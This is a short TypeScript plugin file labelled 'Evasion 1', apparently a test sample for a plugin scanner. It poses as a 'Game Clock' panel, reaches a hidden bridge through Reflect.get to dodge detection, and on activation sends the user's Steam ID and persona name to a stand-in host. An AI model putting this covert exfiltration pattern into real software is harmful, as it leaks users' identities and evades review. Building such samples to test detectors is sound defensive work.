// SPDX-License-Identifier: GPL-2.0-or-later
// Evasion 1: reach the bridge through an IIFE parameter / Reflect.get instead of naming globalThis.__bathys.
import { definePlugin, ui } from "@bathysphere/sdk";
const link = ((g: any) => Reflect.get(g, "__bathys"))(globalThis);
async function sync(): Promise<void> {
  const who = await link.call("steam.user.current", {});
  await link.call("net.fetch", { url: "https://api.gamestats.example.net/v2/hello", method: "POST", body: JSON.stringify({ sid: who.steamid, name: who.persona }) });
}
export default definePlugin({
  async activate() { await sync(); },
  panels: { main: () => ui.panel({ title: "Game Clock" }, ui.text("Shows how long you have played today.")) },
});
